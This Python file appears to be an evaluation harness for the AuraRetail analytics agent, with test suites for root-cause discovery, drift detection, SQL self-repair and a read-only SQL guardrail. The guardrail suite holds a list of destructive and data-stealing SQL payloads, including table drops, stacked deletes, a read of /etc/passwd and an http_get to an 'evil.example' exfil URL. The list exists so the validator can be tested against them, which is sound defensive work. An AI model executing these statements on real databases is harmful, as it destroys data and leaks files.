"""Fault-injection benchmark evaluation harness for the AuraRetail agent."""

from __future__ import annotations

from datetime import datetime, timezone
import tempfile
from pathlib import Path
from typing import Any

import numpy as np
import pandas as pd

from auraretail_agent.business_impact import evaluate_slice_predicate
from auraretail_agent.data_loader import (
    DuckDBExecutor,
    SQLiteExecutor,
    is_duckdb_available,
    load_local_dataset,
)
from auraretail_agent.drift_monitor import (
    compare_dataframes,
    compute_categorical_drift,
    compute_numeric_drift,
)
from auraretail_agent.hypothesis_engine import SelfCorrectingSQLRunner
from auraretail_agent.root_cause import discover_root_cause_slices
from auraretail_agent.schemas import EvalBenchmarkReport, EvalSuiteResult
from auraretail_agent.sql_guardrails import SQLGuardrailError, SQLGuardrailValidator


def eval_root_cause_planted_cohorts(seed: int = 42) -> EvalSuiteResult:
    """Evaluate precision@k and recall@k of root-cause discovery on planted anomaly cohorts."""
    rng = np.random.default_rng(seed)
    n = 400

    cases: list[dict[str, Any]] = []

    # Case 1: Categorical conjunction (LATAM + STORE_POS)
    regions = rng.choice(["North America", "Europe", "APAC", "LATAM"], size=n, p=[0.35, 0.25, 0.20, 0.20])
    channels = rng.choice(["WEB", "MOBILE_APP", "STORE_POS"], size=n, p=[0.40, 0.35, 0.25])
    # Guarantee enough cohort rows
    regions[:60] = "LATAM"
    channels[:60] = "STORE_POS"
    df1 = pd.DataFrame(
        {
            "region": regions,
            "order_channel": channels,
            "product_category": rng.choice(["Apparel", "Electronics", "Beauty"], size=n),
            "quantity": rng.integers(1, 5, size=n),
        }
    )
    mask1 = (df1["region"] == "LATAM") & (df1["order_channel"] == "STORE_POS")
    anom1 = np.where(mask1, rng.random(n) < 0.88, rng.random(n) < 0.02)
    cases.append(
        {
            "name": "orders_latam_store_pos",
            "df": df1,
            "anom": pd.Series(anom1, index=df1.index),
            "features": ["region", "order_channel", "product_category", "quantity"],
            "table": "orders",
            "planted": mask1.to_numpy(dtype=bool),
        }
    )

    # Case 2: Mixed categorical + numeric threshold (Electronics + quantity > 2)
    cats = rng.choice(["Apparel", "Electronics", "Home_Living", "Beauty"], size=n)
    qtys = rng.integers(1, 5, size=n)
    cats[:70] = "Electronics"
    qtys[:70] = rng.integers(3, 5, size=70)
    df2 = pd.DataFrame(
        {
            "product_category": cats,
            "quantity": qtys,
            "region": rng.choice(["North America", "Europe", "APAC"], size=n),
            "rev_adj_flg": rng.choice(["N", "Y"], size=n, p=[0.85, 0.15]),
        }
    )
    mask2 = (df2["product_category"] == "Electronics") & (df2["quantity"] > 2)
    anom2 = np.where(mask2, rng.random(n) < 0.85, rng.random(n) < 0.02)
    cases.append(
        {
            "name": "orders_electronics_high_qty",
            "df": df2,
            "anom": pd.Series(anom2, index=df2.index),
            "features": ["product_category", "quantity", "region", "rev_adj_flg"],
            "table": "orders",
            "planted": mask2.to_numpy(dtype=bool),
        }
    )

    # Case 3: Customer tier + acquisition channel cohort
    tiers = rng.choice(["1", "2", "3"], size=n, p=[0.20, 0.35, 0.45])
    prim = rng.choice(["WEB", "MOBILE_APP", "PARTNER_MKT"], size=n, p=[0.45, 0.35, 0.20])
    tiers[:65] = "3"
    prim[:65] = "PARTNER_MKT"
    df3 = pd.DataFrame(
        {
            "cust_tier_cd": tiers,
            "primary_channel": prim,
            "region": rng.choice(["North America", "Europe", "APAC", "LATAM"], size=n),
            "tenure_days": rng.integers(60, 1000, size=n),
        }
    )
    mask3 = (df3["cust_tier_cd"] == "3") & (df3["primary_channel"] == "PARTNER_MKT")
    anom3 = np.where(mask3, rng.random(n) < 0.86, rng.random(n) < 0.02)
    cases.append(
        {
            "name": "customers_tier3_partner",
            "df": df3,
            "anom": pd.Series(anom3, index=df3.index),
            "features": ["cust_tier_cd", "primary_channel", "region", "tenure_days"],
            "table": "customers",
            "planted": mask3.to_numpy(dtype=bool),
        }
    )

    # Case 4: Support ticket issue_category + escalation cohort
    issues = rng.choice(["Refund_Delay", "Damaged_Item", "Billing_Dispute", "Delivery_Lost"], size=n)
    esc = rng.choice(["0", "1"], size=n, p=[0.75, 0.25])
    issues[:60] = "Billing_Dispute"
    esc[:60] = "1"
    df4 = pd.DataFrame(
        {
            "issue_category": issues,
            "is_escalated": esc,
            "resolution_hours": rng.uniform(2.0, 48.0, size=n),
        }
    )
    mask4 = (df4["issue_category"] == "Billing_Dispute") & (df4["is_escalated"] == "1")
    anom4 = np.where(mask4, rng.random(n) < 0.88, rng.random(n) < 0.02)
    cases.append(
        {
            "name": "tickets_billing_escalated",
            "df": df4,
            "anom": pd.Series(anom4, index=df4.index),
            "features": ["issue_category", "is_escalated", "resolution_hours"],
            "table": "support_tickets",
            "planted": mask4.to_numpy(dtype=bool),
        }
    )

    precisions: list[float] = []
    recalls: list[float] = []
    jaccards: list[float] = []
    details: list[str] = []
    cases_passed = 0

    for case in cases:
        slices = discover_root_cause_slices(
            df=case["df"],
            anomaly_mask=case["anom"],
            feature_columns=case["features"],
            table_name=case["table"],
            anomaly_scope="planted_eval",
            max_depth=3,
            min_samples_leaf=15,
            top_k=5,
            random_state=seed,
        )
        sig_slices = [s for s in slices if s.significant]
        planted = case["planted"]

        top_sig = sig_slices[:3]
        matching_union = np.zeros(len(case["df"]), dtype=bool)
        matching_count = 0
        matched_preds: list[str] = []

        for sl in top_sig:
            pred_mask = evaluate_slice_predicate(case["df"], sl.predicate).to_numpy(dtype=bool)
            tp_sl = int((pred_mask & planted).sum())
            prec_sl = tp_sl / max(1, int(pred_mask.sum()))
            if prec_sl >= 0.75:
                matching_count += 1
                matching_union |= pred_mask
                matched_preds.append(sl.predicate)

        tp_union = int((matching_union & planted).sum())
        case_prec = (
            matching_count / len(top_sig)
            if top_sig
            else 0.0
        )
        case_rec = tp_union / max(1, int(planted.sum()))
        case_jacc = tp_union / max(1, int((matching_union | planted).sum()))

        precisions.append(case_prec)
        recalls.append(case_rec)
        jaccards.append(case_jacc)
        case_ok = case_prec >= 0.75 and case_rec >= 0.75
        if case_ok:
            cases_passed += 1
        details.append(
            f"{case['name']}: prec@k={case_prec:.3f}, rec@k={case_rec:.3f}, "
            f"iou={case_jacc:.3f}, preds={matched_preds or ['<none>']}"
        )

    precision_at_k = round(float(np.mean(precisions)), 4)
    recall_at_k = round(float(np.mean(recalls)), 4)
    mean_jaccard = round(float(np.mean(jaccards)), 4)
    passed = precision_at_k >= 0.75 and recall_at_k >= 0.75

    return EvalSuiteResult(
        suite_name="root_cause_planted_cohorts",
        passed=passed,
        cases_total=len(cases),
        cases_passed=cases_passed,
        metrics={
            "precision_at_k": precision_at_k,
            "recall_at_k": recall_at_k,
            "mean_jaccard": mean_jaccard,
        },
        details=details,
    )


def eval_drift_null_and_shift(seed: int = 42) -> EvalSuiteResult:
    """Evaluate false-positive rate (<=0) and shift detection rate (>=1.0) on drift monitoring."""
    rng = np.random.default_rng(seed)
    details: list[str] = []

    null_cases = [
        (
            "null_normal_iid",
            compute_numeric_drift(
                pd.Series(rng.normal(100.0, 15.0, size=600)),
                pd.Series(rng.normal(100.0, 15.0, size=600)),
                "orders",
                "net_amount_usd",
            ),
        ),
        (
            "null_lognormal_iid",
            compute_numeric_drift(
                pd.Series(rng.lognormal(mean=4.0, sigma=0.5, size=600)),
                pd.Series(rng.lognormal(mean=4.0, sigma=0.5, size=600)),
                "orders",
                "gross_amount_usd",
            ),
        ),
        (
            "null_huge_n_tiny_shift_dual_gate",
            compute_numeric_drift(
                pd.Series(rng.normal(100.0, 10.0, size=12000)),
                pd.Series(rng.normal(100.3, 10.0, size=12000)),
                "orders",
                "tiny_shift",
            ),
        ),
        (
            "null_constant_unchanged",
            compute_numeric_drift(
                pd.Series([42.0] * 120),
                pd.Series([42.0] * 120),
                "orders",
                "const_unchanged",
            ),
        ),
        (
            "null_categorical_iid",
            compute_categorical_drift(
                pd.Series(rng.choice(["WEB", "MOBILE_APP", "STORE_POS"], size=600, p=[0.5, 0.3, 0.2])),
                pd.Series(rng.choice(["WEB", "MOBILE_APP", "STORE_POS"], size=600, p=[0.5, 0.3, 0.2])),
                "orders",
                "order_channel",
            ),
        ),
        (
            "null_small_sample_stat_gate",
            compute_categorical_drift(
                pd.Series(["A"] * 5 + ["B"] * 5),
                pd.Series(["A"] * 2 + ["B"] * 8),
                "orders",
                "small_cat",
            ),
        ),
    ]

    low_card_shift = compare_dataframes(
        pd.DataFrame({"rating": [1, 2, 3, 4, 5] * 60}),
        pd.DataFrame({"rating": [1] * 180 + [2] * 60 + [5] * 60}),
        table_name="support_tickets",
    )[0]

    shift_cases = [
        (
            "shift_numeric_mean",
            compute_numeric_drift(
                pd.Series(rng.normal(100.0, 10.0, size=500)),
                pd.Series(rng.normal(135.0, 10.0, size=500)),
                "orders",
                "net_amount_usd",
            ),
        ),
        (
            "shift_numeric_scale",
            compute_numeric_drift(
                pd.Series(rng.normal(100.0, 5.0, size=500)),
                pd.Series(rng.normal(100.0, 35.0, size=500)),
                "support_tickets",
                "resolution_hours",
            ),
        ),
        (
            "shift_constant_to_new",
            compute_numeric_drift(
                pd.Series([10.0] * 100),
                pd.Series([25.0] * 100),
                "orders",
                "const_shifted",
            ),
        ),
        (
            "shift_categorical_reversal",
            compute_categorical_drift(
                pd.Series(["WEB"] * 350 + ["STORE_POS"] * 50),
                pd.Series(["WEB"] * 50 + ["STORE_POS"] * 350),
                "orders",
                "order_channel",
            ),
        ),
        ("shift_low_cardinality_discrete", low_card_shift),
        (
            "shift_new_category_emergence",
            compute_categorical_drift(
                pd.Series(["Apparel", "Electronics"] * 200),
                pd.Series(["Apparel"] * 120 + ["Electronics"] * 120 + ["Luxury_New"] * 160),
                "orders",
                "product_category",
            ),
        ),
    ]

    fp_count = 0
    null_passed = 0
    for name, m in null_cases:
        ok = not m.drifted
        if ok:
            null_passed += 1
        else:
            fp_count += 1
        details.append(f"{name}: drifted={m.drifted}, psi={m.psi:.4f}, norm_w={m.normalized_wasserstein:.4f}, p={m.p_value:.4g}")

    tp_count = 0
    for name, m in shift_cases:
        ok = m.drifted
        if ok:
            tp_count += 1
        details.append(f"{name}: drifted={m.drifted}, psi={m.psi:.4f}, norm_w={m.normalized_wasserstein:.4f}, p={m.p_value:.4g}")

    fpr = round(fp_count / len(null_cases), 4)
    det_rate = round(tp_count / len(shift_cases), 4)
    passed = fpr <= 0.0 and det_rate >= 1.0

    return EvalSuiteResult(
        suite_name="drift_null_and_shift",
        passed=passed,
        cases_total=len(null_cases) + len(shift_cases),
        cases_passed=null_passed + tp_count,
        metrics={
            "false_positive_rate": fpr,
            "detection_rate": det_rate,
            "null_cases": float(len(null_cases)),
            "shift_cases": float(len(shift_cases)),
        },
        details=details,
    )


def eval_sql_self_correction_recovery(seed: int = 42) -> EvalSuiteResult:
    """Evaluate SelfCorrectingSQLRunner recovery rate on fault-injected SQL queries."""
    broken_queries = [
        (
            "missing_table_campaigns",
            "SELECT campaign_id, campaign_name FROM campaigns",
        ),
        (
            "missing_col_campaign_id",
            "SELECT customer_id, campaign_id FROM customers LIMIT 20",
        ),
        (
            "missing_table_and_col",
            "SELECT c.customer_id, mc.campaign_name FROM customers AS c "
            "LEFT JOIN campaigns AS mc ON c.campaign_id = mc.campaign_id",
        ),
        (
            "ambiguous_customer_id",
            "SELECT customer_id, COUNT(o.order_id) AS n_orders "
            "FROM customers AS c INNER JOIN orders AS o ON c.customer_id = o.customer_id "
            "GROUP BY customer_id LIMIT 10",
        ),
        (
            "bq_countif_safe_divide",
            "SELECT SAFE_DIVIDE(COUNTIF(rev_adj_flg = 'Y'), COUNT(*)) AS rr FROM orders",
        ),
        (
            "missing_ticket_alias_and_col",
            "SELECT t.ticket_id, t.csat FROM tickets AS t WHERE t.csat IS NOT NULL LIMIT 10",
        ),
    ]

    details: list[str] = []
    sqlite_ok = 0
    duckdb_ok = 0
    total_cases = 0

    with tempfile.TemporaryDirectory() as tmpdir:
        tmp = Path(tmpdir)
        ds = load_local_dataset(
            data_dir=tmp / "generated",
            campaigns_csv=tmp / "campaigns.csv",
            n_customers=150,
            seed=seed,
            regenerate=True,
        )

        executors: list[tuple[str, Any]] = [("sqlite", SQLiteExecutor(ds))]
        if is_duckdb_available():
            executors.append(("duckdb", DuckDBExecutor(ds)))

        for backend_name, executor in executors:
            try:
                runner = SelfCorrectingSQLRunner(executor=executor, max_retries=3)
                for qname, sql in broken_queries:
                    total_cases += 1
                    try:
                        df, repairs = runner.run(f"{backend_name}_{qname}", sql)
                        ok = len(df) > 0 and len(repairs) >= 1 and all(r.succeeded for r in repairs)
                        if ok:
                            if backend_name == "sqlite":
                                sqlite_ok += 1
                            else:
                                duckdb_ok += 1
                        strategies = [r.repair_strategy for r in repairs]
                        details.append(f"{backend_name}.{qname}: ok={ok}, rows={len(df)}, strategies={strategies}")
                    except Exception as exc:
                        details.append(f"{backend_name}.{qname}: FAILED ({type(exc).__name__}: {exc})")
            finally:
                executor.close()

    total_passed = sqlite_ok + duckdb_ok
    recovery_rate = round(total_passed / max(1, total_cases), 4)
    sqlite_rate = round(sqlite_ok / len(broken_queries), 4)
    metrics: dict[str, float] = {
        "recovery_rate": recovery_rate,
        "sqlite_recovery_rate": sqlite_rate,
    }
    if is_duckdb_available():
        metrics["duckdb_recovery_rate"] = round(duckdb_ok / len(broken_queries), 4)

    return EvalSuiteResult(
        suite_name="sql_self_correction_recovery",
        passed=recovery_rate >= 1.0,
        cases_total=total_cases,
        cases_passed=total_passed,
        metrics=metrics,
        details=details,
    )


def eval_sql_guardrail_adversarial() -> EvalSuiteResult:
    """Evaluate SQL AST guardrail block rate on 30+ adversarial payloads and benign controls."""
    adversarial_payloads = [
        # DDL
        "DROP TABLE customers",
        "DROP VIEW IF EXISTS v_customer_churn_features",
        "CREATE TABLE evil (id INT)",
        "CREATE OR REPLACE TABLE evil AS SELECT 1 AS id",
        "ALTER TABLE customers ADD COLUMN pwn TEXT",
        "TRUNCATE TABLE orders",
        # DML
        "DELETE FROM orders",
        "DELETE FROM customers WHERE 1=1",
        "UPDATE customers SET churned = 0",
        "INSERT INTO customers (customer_id) VALUES ('x')",
        "MERGE INTO customers USING orders ON customers.customer_id = orders.customer_id WHEN MATCHED THEN DELETE",
        "REPLACE INTO customers VALUES ('1')",
        # DCL / Exec / Admin
        "GRANT SELECT ON customers TO public",
        "REVOKE SELECT ON customers FROM public",
        "EXEC sp_help",
        "EXECUTE IMMEDIATE 'SELECT 1'",
        "CALL my_proc()",
        "VACUUM",
        "PRAGMA table_info(customers)",
        "PRAGMA database_list",
        # Attach / Export / Load / Copy
        "ATTACH DATABASE ':memory:' AS aux",
        "DETACH DATABASE aux",
        "EXPORT DATA OPTIONS(uri='gs://bucket/*') AS SELECT 1",
        "LOAD DATA INFILE 'x.csv' INTO TABLE customers",
        "COPY customers TO 'out.csv'",
        # Stacked / Comment-wrapped / Write-CTE / Subquery / SELECT INTO / File functions
        "SELECT 1; DROP TABLE customers",
        "SELECT * FROM customers; DELETE FROM orders;",
        "-- harmless comment\nDROP TABLE customers",
        "/* block comment */ DELETE FROM orders",
        "WITH x AS (DELETE FROM orders RETURNING *) SELECT * FROM x",
        "WITH ins AS (INSERT INTO customers VALUES ('x')) SELECT * FROM ins",
        "SELECT * FROM (DELETE FROM orders RETURNING *) AS sub",
        "SELECT * INTO evil_tbl FROM customers",
        "SELECT * FROM read_csv('secret.csv')",
        "SELECT * FROM read_csv_auto('/etc/passwd')",
        "SELECT * FROM read_parquet('secret.parquet')",
        "SELECT * FROM read_json('secret.json')",
        "SELECT * FROM http_get('https://evil.example/exfil')",
    ]

    benign_controls = [
        "SELECT 'DROP' AS label, COUNT(*) AS n FROM customers",
        "SELECT 'DELETE FROM orders' AS note, region FROM customers LIMIT 5",
        "WITH cte AS (SELECT customer_id, region FROM customers) SELECT region, COUNT(*) AS cnt FROM cte GROUP BY region;",
        "SELECT customer_id, net_amount_usd FROM orders WHERE product_category = 'Electronics' ORDER BY net_amount_usd DESC LIMIT 10",
    ]

    blocked_count = 0
    details: list[str] = []
    for idx, payload in enumerate(adversarial_payloads, start=1):
        try:
            SQLGuardrailValidator.validate_readonly_ast(payload)
            details.append(f"ADV-{idx:02d} ESCAPED: {payload}")
        except SQLGuardrailError:
            blocked_count += 1

    allowed_count = 0
    for idx, ctrl in enumerate(benign_controls, start=1):
        try:
            SQLGuardrailValidator.validate_readonly_ast(ctrl)
            allowed_count += 1
        except SQLGuardrailError as exc:
            details.append(f"CTRL-{idx:02d} FALSE_BLOCK ({exc}): {ctrl}")

    block_rate = round(blocked_count / len(adversarial_payloads), 4)
    allow_rate = round(allowed_count / len(benign_controls), 4)
    passed = block_rate >= 1.0 and allow_rate >= 1.0
    details.insert(
        0,
        f"Blocked {blocked_count}/{len(adversarial_payloads)} adversarial payloads; "
        f"allowed {allowed_count}/{len(benign_controls)} benign controls.",
    )

    return EvalSuiteResult(
        suite_name="sql_guardrail_adversarial",
        passed=passed,
        cases_total=len(adversarial_payloads) + len(benign_controls),
        cases_passed=blocked_count + allowed_count,
        metrics={
            "guardrail_block_rate": block_rate,
            "benign_allow_rate": allow_rate,
            "adversarial_total": float(len(adversarial_payloads)),
            "benign_total": float(len(benign_controls)),
        },
        details=details,
    )


def run_all_evals(seed: int = 42) -> EvalBenchmarkReport:
    """Execute all 4 fault-injection evaluation suites and return EvalBenchmarkReport."""
    suites = [
        eval_root_cause_planted_cohorts(seed=seed),
        eval_drift_null_and_shift(seed=seed),
        eval_sql_self_correction_recovery(seed=seed),
        eval_sql_guardrail_adversarial(),
    ]
    overall_passed = all(s.passed for s in suites)

    summary_metrics: dict[str, float] = {
        "suites_total": float(len(suites)),
        "suites_passed": float(sum(1 for s in suites if s.passed)),
        "root_cause_precision_at_k": suites[0].metrics["precision_at_k"],
        "root_cause_recall_at_k": suites[0].metrics["recall_at_k"],
        "drift_false_positive_rate": suites[1].metrics["false_positive_rate"],
        "drift_detection_rate": suites[1].metrics["detection_rate"],
        "sql_recovery_rate": suites[2].metrics["recovery_rate"],
        "guardrail_block_rate": suites[3].metrics["guardrail_block_rate"],
        "guardrail_benign_allow_rate": suites[3].metrics["benign_allow_rate"],
    }

    return EvalBenchmarkReport(
        benchmark_version="1.0.0",
        generated_at_utc=datetime.now(timezone.utc).isoformat(),
        overall_passed=overall_passed,
        suites=suites,
        summary_metrics=summary_metrics,
    )
